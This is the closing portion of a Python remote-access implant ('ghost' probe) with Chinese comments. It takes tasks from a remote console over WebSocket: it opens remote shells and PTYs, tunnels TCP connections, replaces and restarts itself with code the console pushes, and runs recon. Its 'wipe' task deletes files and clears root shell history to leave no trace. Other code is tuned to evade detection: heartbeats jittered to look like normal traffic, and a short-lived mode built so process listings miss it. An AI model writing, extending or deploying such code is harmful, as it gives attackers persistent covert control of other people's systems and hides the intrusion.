                eg.append({"to": "%s:%d" % (h, p), "ok": ok, "ms": int((time.time() - t0) * 1000), "err": err})
            r["egress"] = eg
            send({"t": "res", "k": k, "ok": True, "recon": r})
        elif t == "wipe":
            # 无痕：只清自己留下的痕迹（显式路径 + 可选 shell 历史清零）
            import shutil as _sh2
            wiped = []; werr = []
            for p in (task.get("paths") or []):
                try:
                    if os.path.isdir(p):
                        _sh2.rmtree(p, ignore_errors=True)
                    elif os.path.exists(p):
                        os.remove(p)
                    wiped.append(p)
                except Exception as e:
                    werr.append(str(e)[:80])
            if task.get("hist"):
                for h in ["/root/.bash_history", "/root/.ash_history",
                          os.path.join(os.path.expanduser("~"), ".bash_history")]:
                    try:
                        if os.path.exists(h):
                            open(h, "w").close(); wiped.append(h)
                    except Exception:
                        pass
            send({"t": "res", "k": k, "ok": True, "wiped": wiped, "errs": werr})
        elif t == "sh":
            sess_open(task.get("sid") or str(random.randint(1000, 9999)), task.get("cmd"),
                      task.get("cols", 100), task.get("rows", 30))
        elif t == "pty":
            sid = task.get("sid")
            with SESS_LOCK:
                fd = SESS_FD.get(sid)
            if fd is not None:
                try:
                    os.write(fd, task.get("d", "").encode())
                except Exception as e:
                    send({"t": "out", "sid": sid, "d": "\r\n[写入失败: %s]\r\n" % e})
            else:
                send({"t": "out", "sid": sid, "d": "\r\n[会话已不存在, 请重开]\r\n"})
        elif t == "upgrade":
            # 控制台把新版探针整份推过来（base64）。先写 .new、编译校验通过才替换自身，
            # 失败保留旧文件；替换成功后原地 execv 重启（env 保留，令牌不落盘不变）。
            import hashlib
            import py_compile
            blob = base64.b64decode(task.get("b64", ""))
            want = task.get("sha256", "")
            got = hashlib.sha256(blob).hexdigest()
            if want and got != want:
                send({"t": "res", "k": k, "ok": False, "err": "sha256 不匹配"})
            elif not blob:
                send({"t": "res", "k": k, "ok": False, "err": "空包"})
            else:
                me = os.path.abspath(__file__)
                new = me + ".new"
                _err = None
                try:
                    with open(new, "wb") as f:
                        f.write(blob)
                    py_compile.compile(new, doraise=True)
                except Exception as e:
                    _err = e
                    try:
                        os.remove(new)
                    except Exception:
                        pass
                    # 自身目录只读/不可写（moonbase /app 只读、bhost-mc /data/.gh 属 root）
                    # → 退到 /tmp 落盘，execv 从 /tmp 起新版
                    if getattr(e, "errno", None) in (13, 30, 28):
                        try:
                            new = "/tmp/ghost.py.new"
                            with open(new, "wb") as f:
                                f.write(blob)
                            py_compile.compile(new, doraise=True)
                            me = "/tmp/ghost.py"
                            _err = None
                        except Exception as e2:
                            _err = e2
                if _err is not None:
                    send({"t": "res", "k": k, "ok": False, "err": "编译校验失败: %s" % _err})
                else:
                    send({"t": "res", "k": k, "ok": True, "sha256": got,
                          "size": len(blob), "from": GVERSION, "file": me})
                    try:
                        os.replace(new, me)
                    except Exception as e:
                        send({"t": "res", "k": k, "ok": False, "err": "替换失败: %s" % e})
                    else:
                        def _restart():
                            time.sleep(2)   # 留时间把 res 发出去
                            try:
                                os.execv(sys.executable, [sys.executable, me] + sys.argv[1:])
                            except Exception:
                                os._exit(3)
                        threading.Thread(target=_restart, daemon=False).start()
        elif t == "resize":
            sid = task.get("sid")
            with SESS_LOCK:
                fd = SESS_FD.get(sid)
            if fd is not None:
                try:
                    import fcntl, termios
                    fcntl.ioctl(fd, termios.TIOCSWINSZ,
                                struct.pack("HHHH", int(task.get("rows", 30)), int(task.get("cols", 100)), 0, 0))
                except Exception:
                    pass
        elif t == "kill_sess":
            sid = task.get("sid")
            with SESS_LOCK:
                p = SESS.pop(sid, None)
                fd = SESS_FD.pop(sid, None)
            if p:
                try:
                    p.kill()
                except Exception:
                    pass
            if fd is not None:
                try:
                    os.close(fd)
                except Exception:
                    pass
            send({"t": "out", "sid": sid, "d": "\r\n[已终止]\r\n"})
        elif t == "sessions":
            with SESS_LOCK:
                send({"t": "res", "k": k, "ok": True, "sessions": list(SESS.keys())})
        elif t == "tcp_open":
            tcp_open(task.get("sid"), task.get("host"), task.get("port"))
        elif t == "tcp_data":
            sid = task.get("sid")
            try:
                _d = base64.b64decode(task.get("d", ""))
            except Exception:
                _d = b""
            if _d:
                _tcp_write(sid, _d)
        elif t == "tcp_close":
            sid = task.get("sid")
            with TCP_LOCK:
                s = TCP.pop(sid, None)
                TCPQ.pop(sid, None)
            if s:
                try:
                    s.close()
                except Exception:
                    pass
        elif t == "hb":
            send({"t": "hb", "ts": int(time.time())})
    except Exception as e:
        send({"t": "res", "k": k, "ok": False, "err": str(e)[:200]})

# ---------------- 任务并发：固定工人 + 队列 ----------------
# 每条任务都开一个新线程是隐患：容器 pids.max 常见 128（线程也占名额），
# 一旦瞬间并发上量，threading.Thread() 会抛 "can't start new thread"，
# 连心跳线程都起不来 → 控制台判定失联，而进程还活着。改成有界队列 + 固定工人。
TASK_Q = queue.Queue(maxsize=64)
WORKERS = int(os.environ.get("GH_WORKERS", "6"))


def _worker():
    while True:
        task = TASK_Q.get()
        try:
            handle(task)
        except Exception as e:
            log("任务异常: %s" % str(e)[:120])
        finally:
            TASK_Q.task_done()


def _submit(task):
    try:
        TASK_Q.put_nowait(task)
        return True
    except queue.Full:
        try:
            send({"t": "res", "k": task.get("k"), "ok": False, "err": "探针任务队列已满"})
        except Exception:
            pass
        return False


# ---------------- 主循环 ----------------
def _self_metrics():
    """把探针自己的开销上报，便于早期发现资源压力（比事后猜掉线强）。"""
    try:
        st = open("/proc/self/status").read()
        rss = th = 0
        for line in st.splitlines():
            if line.startswith("VmRSS:"):
                rss = int(line.split()[1]) // 1024
            elif line.startswith("Threads:"):
                th = int(line.split()[1])
        fd = len(os.listdir("/proc/self/fd"))
        cpu = 0.0
        try:
            f = open("/proc/self/stat").read().split()
            cpu = round((int(f[13]) + int(f[14])) / max(os.sysconf("SC_CLK_TCK"), 1), 1)
        except Exception:
            pass
        return {"rss": rss, "th": th, "fd": fd, "cpu": cpu}
    except Exception:
        return {}


def heartbeat(gen):
    while True:
        # 抖动间隔 + 拉长到 40~70s：控制台判活阈值 120s，留双倍余量；
        # 单位时间报文更少，链路特征更接近一个普通的常驻连接。
        time.sleep(random.uniform(40, 70))
        # 会话换代后旧线程必须自杀：否则每重连一次就多一条心跳线程，且它们共用全局
        # _WS，会在新连接上抢在 hello 之前发 hb，控制台按「首帧不是 hello」踢掉 → 探针
        # 死在重连循环里再也上不了线（这是探针“莫名消失”的根因）。
        if gen != _GEN:
            return
        send({"t": "hb", "ts": int(time.time()), "up": _uptime(), "m": _self_metrics(), "net": _net_snap()})

def session():
    global _WS, _GEN
    if not HOST:
        print("缺少控制台地址: --host 或 GH_HOST", file=sys.stderr)
        sys.exit(2)
    _GEN += 1
    gen = _GEN
    ws = RawWS(HOST, PORT, PATH, tls=TLS)
    _WS = ws
    time.sleep(0.8)   # 给隧道/反代留出建链时间,避免首帧被吞
    ws.send_text(enc({"t": "hello", "token": TOKEN, "info": hello()}))
    log("已接入控制台 %s:%d" % (HOST, PORT))
    threading.Thread(target=heartbeat, args=(gen,), daemon=True).start()
    last_rx = time.time()
    while True:
        msg = ws.recv(timeout=70)
        if not msg:
            pass
        else:
            last_rx = time.time()
        # 半开连接看门狗：控制台每收到一次心跳都会回 pong，正常情况 70 秒内必有回包。
        # 150 秒收不到任何东西 = 这条链路其实已经死了（隧道换边/对端被回收），
        # 之前会一直傻等，表现为「探针在线但控制台显示掉线」，最长要等几分钟才恢复。
        if time.time() - last_rx > 150:
            raise ConnectionError("链路静默 %ds，判为半开连接，主动重连" % int(time.time() - last_rx))
        if not msg:
            continue
        try:
            task = dec(msg.decode(errors="replace"))
        except Exception:
            continue
        if task.get("t") in ("hb", "pong"):
            continue
        if task.get("t") == "ping":     # 控制台的主动探活：立刻回 pong
            send({"t": "pong", "ts": int(time.time())})
            continue
        _submit(task)

# 短命模式不支持的任务：这些要靠常驻连接维持会话状态
_LONG_T = {"sess_open", "sess_close", "sh", "pty", "tcp_open", "tcp_data",
           "tcp_close", "tcp_listen", "socks"}


def once_session(wait=None):
    """短命会话：连上 → hello → 等一条任务 → 同步执行回传 → 断开退出。

    配合 systemd timer / cron 每 30~60 秒触发一次，进程只活几秒，
    ps 抓不到窗口，按名字杀进程的防护完全失效。
    代价：pty/socks/隧道这类长会话不可用（会显式回错误，不静默失败）。
    """
    global _WS, _GEN
    if not HOST:
        print("缺少控制台地址: --host 或 GH_HOST", file=sys.stderr)
        sys.exit(2)
    _GEN += 1
    ws = RawWS(HOST, PORT, PATH, tls=TLS)
    _WS = ws
    time.sleep(0.8)                      # 给隧道/反代留建链时间
    ws.send_text(enc({"t": "hello", "token": TOKEN, "info": hello()}))
    log("once: 已接入 %s:%d" % (HOST, PORT))
    deadline = time.time() + (WAIT if wait is None else wait)
    done = 0
    while time.time() < deadline:
        left = max(1.0, deadline - time.time())
        msg = ws.recv(timeout=left)
        if not msg:
            continue
        try:
            task = dec(msg.decode(errors="replace"))
        except Exception:
            continue
        t = task.get("t")
        if t in ("hb", "pong"):
            continue
        if t == "ping":
            send({"t": "pong", "ts": int(time.time())})
            continue
        if t in _LONG_T:
            send({"t": "res", "k": task.get("k"), "ok": False,
                  "err": "once 模式不支持长会话任务(%s)，请用常驻模式" % t})
            continue
        handle(task)
        done += 1
        time.sleep(0.4)                  # 给回传留出时间
        if POLL <= 0:
            break                        # 非轮询：干完一件就退出
    try:
        ws.close()
    except Exception:
        pass
    log("once: 处理 %d 个任务，退出" % done)


_SI_FD = None


def _acquire_single_instance():
    # 容器里常有好几个守护(entrypoint / guard.sh / 面板 startCommand)各拉一份探针，
    # 没有锁会囤出 3~5 个实例互相抢同一条连接。按 GH_NAME 分锁，同宿主机多机不互撞。
    global _SI_FD
    try:
        import fcntl
        key = "".join(c if (c.isalnum() or c in "._-") else "_" for c in (NAME or "default"))[:40]
        fd = open("/tmp/.gh-%s.lck" % key, "a+")
        fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
        fd.seek(0); fd.truncate(); fd.write(str(os.getpid())); fd.flush()
        _SI_FD = fd
        return True
    except Exception:
        return False


def main():
    global _RECONNECTS, _LAST_ERR
    if not ONCE and not _acquire_single_instance():
        log("已有实例在跑(单实例锁), 本进程退出")
        return
    if ONCE:
        # 短命/轮询模式：不起 worker 线程（handle 同步执行），不留常驻进程
        while True:
            try:
                once_session()
            except KeyboardInterrupt:
                log("手动退出")
                return
            except Exception as e:
                _RECONNECTS += 1
                _LAST_ERR = "%s: %s" % (type(e).__name__, str(e)[:70])
                log("once 失败(%s)" % _LAST_ERR)
            if POLL <= 0:
                return
            time.sleep(max(3, POLL))
    for _ in range(WORKERS):
        threading.Thread(target=_worker, daemon=True).start()
    threading.Thread(target=_net_sample_loop, daemon=True).start()
    backoff = 2
    while True:
        t0 = time.time()
        try:
            session()
        except KeyboardInterrupt:
            log("手动退出")
            return
        except Exception as e:
            _RECONNECTS += 1
            _LAST_ERR = "%s: %s" % (type(e).__name__, str(e)[:70])
            # 连上后稳定运行过 30 秒就重置退避, 避免短暂断线后久等
            if time.time() - t0 > 30:
                backoff = 2
            wait = backoff + random.uniform(0, backoff * 0.5)   # 抖动，避免整批同时重连
            log("断连(%s), %.0fs 后重连" % (str(e)[:70], wait))
            time.sleep(wait)
            backoff = min(backoff * 2, 90)

if __name__ == "__main__":
    main()
